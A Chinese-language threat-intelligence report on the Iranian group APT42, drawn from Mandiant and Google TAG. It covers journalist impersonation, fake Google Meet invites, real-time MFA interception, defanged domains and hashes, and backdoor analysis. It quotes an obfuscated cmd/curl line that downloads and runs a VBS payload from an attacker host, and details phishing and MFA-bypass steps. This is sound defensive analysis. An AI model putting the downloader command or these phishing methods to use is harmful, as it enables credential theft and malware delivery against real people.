# [APT] APT42冒充记者与智库会议发送伪造Google Meet邀约短链窃取双重认证凭据

* **攻击类型**：国家背景高可信社交工程鱼叉钓鱼（多轮长周期对话建信 + Google Sites / 短链跳转高仿 Google Meet 与邮箱登录框 + 实时 MFA/设备弹窗劫持 + 恶意脚本后门投递）
* **活跃时间与地区**：2019 年起持续活跃（Cluster B 2019 年至今、Cluster A 2021 年至今、Cluster C 2022 年至今；云环境入侵集中于 2022–2023 年；最新钓鱼与后门活动覆盖 2024 年 1–8 月） · 重点针对美国、英国、以色列、澳大利亚及中东地区，其中 2024 年 2 月至 7 月底美国与以色列目标约占已知地理瞄准对象的 60% · 仅 2024 年前 8 个月 Google TAG 即瓦解逾 50 起滥用 Google Sites 的伪造 Google Meet 钓鱼行动；2024 年 5–6 月瞄准约十余名拜登与特朗普竞选阵营及美国现/前政府官员个人邮箱，成功入侵至少一名高知名度政治顾问的个人 Gmail 账户
* **涉事软件与样本**：归属伊朗伊斯兰革命卫队情报组织（IRGC-IO），别名 APT42、CALANQUE、Charming Kitten、Mint Sandstorm / Phosphorus、TA453、Yellow Garuda、ITG18；钓鱼套件 `GCollection`（Google）、`LCollection`（Hotmail）、`YCollection`（Yahoo）与 `DWP`（Browser-in-the-Browser）；被仿冒平台与合法服务滥用包括 Google Meet、Google Sites（`sites[.]google[.]com`）、Google Drive、Gmail、Microsoft 365 / Outlook / SharePoint、Dropbox、OneDrive、Skype、LinkedIn、YouTube、Bitly、ngrok、Firebase Storage、`w3spaces[.]com` 与短链服务 `n9[.]cl`；代表性仿冒与钓鱼域名含 `jpost[.]press`、`washinqtonpost[.]press`、`ecomonist[.]org`、`understandingthewar[.]org`、`brookings[.]email`、`aspenlnstitute[.]org`、`mccainlnstitute[.]org`、`washingtonlnstitute[.]org`、`ksview[.]top`、`honest-halcyon-fresher[.]buzz`、`review[.]modification-check[.]online`、`nterview[.]site`、`admin-stable-right[.]top`、`shortlinkview[.]live`、`panel-view[.]live`、`reconsider[.]site`、`last-check-leave[.]buzz`、`email-daemon[.]online`、`bitly[.]org[.]il`、`youtransfer[.]live`、`panel-short-check[.]live`、`check-pabnel-status[.]live`、`checking-paneling[.]live`、`accredit-navigation[.]online`、`drive-file-share[.]site`；C2 与基础设施含 `prism-west-candy[.]glitch[.]me`、`worried-eastern-salto[.]glitch[.]me`、`tnt200[.]mywire[.]org`、`accurate-sprout-porpoise[.]glitch[.]me`、`s3[.]tebi[.]io`、`49.13.194[.]118`、`91.107.150[.]184`；恶意后门及样本哈希含 `NICECURL`（MD5：`c23663ebdfbc340457201dbec7469386`、`853687659483d215309941dae391a68f`、`347b273df245f5e1fcbef32f5b836f1d`、`d5a05212f5931d50bb024567a2873642`）、`TAMECAT`（MD5：`d7bf138d1aa2b70d6204a2f3c3bc72a7`、`081419a484bbf99f278ce636d445b9d8`、`c3b9191f3a3c139ae886c0840709865e`、`9c5337e0b1aef2657948fd5e82bdb4c3`、`dd2653a2543fa44eaeeff3ca82fe3513`）、`NEWSTERMINAL`（SHA-256：`c67cd544a112cab1bb75b3c44df4caf2045ef0af51de9ece11261d6c504add32`）、`OFFICEFUEL`（SHA-256：`bc2597ce09987022ff0498c6710a9b51a1a47ed8082ac044be2838b384157527`、`baac058ddfc96c8aea8c0057077505f0ad3ff20311d999886fed549924404849`）、`FUELDUMP`（SHA-256：`0180f4f29c550aa1ffaa21af51711b29de99fb1d7c932d008a0e9356ae8a7d60`、`f83e2b3be2e6db20806a4b9b216edc7508fa81ce60bf59436d53d3ae435b6060`、`82ae2eb470a5a16ca39ec84b387294eaa3ae82e5ada4b252470c1281e1f31c0a`、`89c1d1b61d7f863f8a651726e29f2ae3de7958f36b49a756069021817947d06c`）及 `GORBLE PS`（SHA-256：`c3486133783379e13ed37c45dc6645cbee4c1c6e62e7988722931eef99c8eaf3`、`33a61ff123713da26f45b399a9828e29ad25fbda7e8994c954d714375ef92156`、`4ac088bf25d153ec2b9402377695b15a28019dc8087d98bd34e10fed3424125f`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：目标侦察、高仿角色建立与多轮无害建信

* **行为序列与强迫交互**：
  1. 攻击者先利用公开营销与社交媒体工具搜集目标个人邮箱地址（相比企业邮箱往往缺少默认 MFA 保护）及实时地理位置，并通过失败登录或密码恢复流程探测目标账户实际启用的第二认证因素（如是否启用 Google Device Prompts 设备弹窗确认）。
  2. 注册与真实知名媒体、智库或 NGO 高度相似的仿冒域名（如将 `i` 替换为 `l` 的 `aspenlnstitute[.]org`、`washingtonlnstitute[.]org`，以及 `jpost[.]press`、`washinqtonpost[.]press`、`understandingthewar[.]org`、`brookings[.]email`），并冒用真实记者或机构高管姓名作为发件人显示名。
  3. **案例 1（媒体记者仿冒）**：2021 年 12 月起，APT42 冒充《耶路撒冷邮报》（The Jerusalem Post）记者 Lahav Harkov，使用 `lahavharkov@jpost[.]press` 向多名目标发送鱼叉邮件。
  4. **案例 2（多轮无害往来与跨平台转场）**：2024 年 4 月后针对以色列前军方高官、航空航天高管及外交官时，APT42 先从多个邮箱服务商发送不含任何恶意链接或附件的纯文本采访邀约邮件，或投递看似无害的 PDF 邀请函，待目标回复或引导至 Signal、Telegram、WhatsApp 等加密通讯工具继续互动并持续数周建信后，再实施下一步投递。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 冒充新闻记者向退役军官与军工高管发送采访邀约，就近期空袭事件征求评论（"emails masquerading as a journalist requesting comment on the recent air strikes"），首轮邮件故意不附带任何恶意内容以诱导收件人回复。
> * 冒充《耶路撒冷邮报》记者名义通过伪造邮箱 `lahavharkov@jpost[.]press` 发送鱼叉联络邮件。

![阶段 1 实景（报告原图）：《耶路撒冷邮报》记者 Lahav Harkov 公开澄清针对仿冒邮箱 lahavharkov@jpost.press 鱼叉邮件的警告帖截图](../../assets/report_screenshots/p2_cred/cloud-google-com-21b84a2a20_87216a35.png)

#### 阶段 2：Google Sites 托管跳板、短链与云盘诱饵文档引流

* **行为序列与强迫交互**：
  1. 信任建立后，APT42 通过邮件正文、加密聊天或看似无害的 PDF 附件投递会议邀请或文件审阅链接，普遍结合 `n9[.]cl`、自建短链域名（如 `bitly[.]org[.]il`、`shortlinkview[.]live`）、`ngrok` 或 JavaScript 重定向隐藏最终落地页。
  2. **Google Meet 伪造邀约案例（2023 年 3 月）**：APT42 使用虚构人权活动家兼研究员人设 `Mona Louri` 发送伪造 Google Meet 会议邀请，链接指向托管在合法 `sites[.]google[.]com` 上的页面，其 HTML 内容内嵌跳转至 APT42 专用钓鱼域；2024 年初至 8 月 Google TAG 累计拦截超 50 起同类利用 Google Sites 引流至伪造 Google Meet 的行动。
  3. **政治请愿与智库 PDF 诱饵案例（2024 年 2–6 月）**：在 Google Sites 伪造以色列犹太人事务局（Jewish Agency for Israel）请愿页（文字嵌入图片中规避文本检测并内嵌 `ngrok` 跳转）；或投递 Dropbox/Google Drive 托管的诱饵文件（如 `"Questionnaire.pdf"` 标题 `"Women’s Struggles and Protest"`、希伯来语及英语双语 `"The Secrets of Gaza Tunnels"`、仿冒 `"Project Aladdin"` 的 PDF），引导点击短链进入钓鱼页面。
* **真实诱骗原话 / 界面文案**：

> **【诱饵文档与页面标题原话】**
> * `"Questionnaire.pdf"` —— `"Women’s Struggles and Protest"`（《问卷调查.pdf》——《女性的抗争与抗议》）
> * `"The Secrets of Gaza Tunnels"`（《加沙地道之谜》）
> * `"7 terrible hours - Qatar Offers Mediation"`（请愿页卡片文案：《可怕的七小时——卡塔尔提出调解》）
> * `"Project Aladdin"`（仿冒“阿拉丁计划”PDF 抬头）

#### 阶段 3：高仿视频会议/云盘门槛页与实时 MFA 凭据拦截

* **行为序列与强迫交互**：
  1. 目标点击跳板链接后，进入高仿 Google Meet 入会等候页、SharePoint/Google Drive 权限门槛页（如提示 `"Access is required"` 要求先验证身份才可打开文件），或浏览器内嵌伪造弹窗（`DWP` 套件的 Browser-in-the-Browser）。
  2. 页面随即渲染与真实界面高度一致的 Google/Gmail、Microsoft 365/Hotmail、Yahoo 或 LinkedIn 重新登录框（如 `GCollection` / `LCollection` / `YCollection` 套件，部分页面预填目标邮箱）。
  3. **多因素认证（MFA）实时绕过**：当目标输入账号密码后，钓鱼套件按提前侦察好的目标安全配置无缝弹出下一步交互——若为短信或动态口令则诱导实时填写一次性验证码与设备 PIN；针对启用设备弹窗确认（Device Prompts）或 DUO 验证的账户，APT42 先尝试伪造 DUO 页面（如 `api-<id>[.]...`）捕获令牌，失败后直接在后台发起真实登录触发推送通知（MFA Push）诱使受害者点击确认，同时勾选 Microsoft `"Keep-me-Signed-In"`（KMSI）维持登录态。
  4. **后门投递分支（2024 年 1–3 月）**：在部分不直接索取云端密码的行动中，诱饵链接从 `drive-file-share[.]site` 下载伪装成 PDF 表单的快捷方式 `onedrive-form.pdf.lnk` 或宏文档，运行后释放 `NICECURL` 或 `TAMECAT` 后门并展示哈佛公共卫生学院访谈反馈表或智库和平议题 PDF（`question-Em.pdf`）作掩护。
* **真实诱骗原话 / 界面文案**：

> **【钓鱼界面提示原话】**
> * `"Access is required"`（仿冒 Google Drive 门槛页提示：“需要访问权限”）
> * `"Sign in"`（高仿登录框主按钮与标题：“登录”）
>
> **【原文转述话术】**
> * 受害者进入托管于 Google Sites 的伪造 Google Meet 页面后，页面要求其输入邮箱凭据以继续参会（"Upon entry, the user was presented with a fake Google Meet page and asked to enter their credentials, which were subsequently sent to the attackers."）。

![阶段 3 实景（报告原图）：Mandiant 披露的 APT42 凭据窃取三阶段攻击流程示意（侦察与社工接触 → 伪造会议/文档诱饵投递 → 仿冒登录页窃取凭据）](../../assets/report_screenshots/p2_cred/cloud-google-com-21b84a2a20_01a5ff05.png)

#### 阶段 4：账户持久化接管与云端情报隐蔽窃密

* **行为序列与强迫交互**：
  1. APT42 使用窃取的账密与 MFA 令牌，从与受害者所在国家相匹配的 ExpressVPN 出口节点或临时 VPS 登录目标 Gmail、Yahoo 或 Microsoft 365 账户，规避异地登录风控。
  2. **持久化驻留**：更改账户恢复邮箱，并在 Gmail、Yahoo 与 Microsoft 365 中利用原为不支持 MFA 的旧客户端设计的**应用专用密码（App Passwords）**功能生成免 MFA 持久口令；在企业环境中修改用户权限以允许通过 Thunderbird 客户端接入拉取邮件。
  3. **潜伏窃密与反取证**：接入 Microsoft 365 OneDrive、Outlook 及 Citrix/RDP 后，使用 Windows 原生命令与开源工具 `PowerHuntShares`（`Invoke-HuntSMBShares`）排查共享权限，定向检索与伊朗外交事务、波斯湾、中东及俄乌冲突相关的文件，使用带密码的 `7-Zip` 压缩包或同名伪装账户（`<victim_org_name>@outlook[.]com`）向外部 OneDrive 转移数据，并在阅毕敏感文档后清除 Google Chrome 浏览器历史记录。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **`NICECURL` 下载执行链与字符串混淆（Mandiant 披露去毒样本特征）**：
  * 快捷方式 `onedrive-form.pdf.lnk`（MD5：`d5a05212f5931d50bb024567a2873642`）通过环境变量字符替换规避命令行关键字检测，先请求载荷落盘至 `%temp%\down.vbs` 再拉起执行（以下域名已做去毒处理）：
    ```bat
    cmd.exe /c set c=cu7rl --s7sl-no-rev7oke -s -d "id=CgYEFk&Prog=2_Mal_vbs.txt&WH=Form.pdf" -X PO7ST hxxps://prism-west-candy[.]glitch[.]me/Down -o %temp%\down.v7bs & call %c:7=% & set b=sta7rt "" "%temp%\down.v7bs" & call %b:7=%
    ```
  * `NICECURL`（VBScript）内部通过 `StrReverse("llehS.tpircsW")` 动态还原 `WScript.Shell` 对象，经 HTTPS 接收 Base64 编码指令并由 `RunCom()` 解析执行 `"kill"`、`"SetNewConfig"` 与 `"Module"`（拉取并执行数据挖掘模块）。
* **`TAMECAT` 多阶段检测与加密通信机制（Mandiant 披露逆向特征）**：
  * 初始加载脚本 `a2.vbs`（MD5：`d7bf138d1aa2b70d6204a2f3c3bc72a7`）通过 WMI 查询终端杀毒软件列表及 `productState`（检测是否运行 Windows Defender），分流执行策略：若存在 Defender 则经 `conhost` 调用 PowerShell 下载加密载荷 `nconf.txt`；否则回退至类似 `NICECURL` 的字符替换 `curl` 下载链。
  * `nconf.txt`（MD5：`081419a484bbf99f278ce636d445b9d8`）内嵌硬编码 Chrome 119 User-Agent 与截断前 3 字符的 Base64 URL（解码指向 `df32s.txt`）；后者经 Base64 解码与字节按位取反（`~$bytesOfRes` 取低 8 位）后还原出 AES 解密函数及全局 C2 地址，最终解密内存中的 `TAMECAT` PowerShell 后门。
  * 持久化标识写入 `%LOCALAPPDATA%\config.txt`，上线回传与响应载荷均采用 AES 加密后 Base64 编码，随机 16 字节 IV 通过自定义 HTTP 请求/响应头 `Content-DPR` 传递；解密后的控制指令以段落符 `¶` 切分为 `Language`（`powershell` 或 `csharp`）、`Command`、`ThreadName` 与 `StartStop`（`downloadutils` / `start` / `stop`）四段执行。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Google Cloud Mandiant: Untangling Iran's APT42 Operations](https://cloud.google.com/blog/topics/threat-intelligence/untangling-iran-apt42-operations)
  * [Google TAG: Iranian-Backed Group Steps Up Phishing Campaigns](https://blog.google/threat-analysis-group/iranian-backed-group-steps-up-phishing-campaigns-against-israel-us)
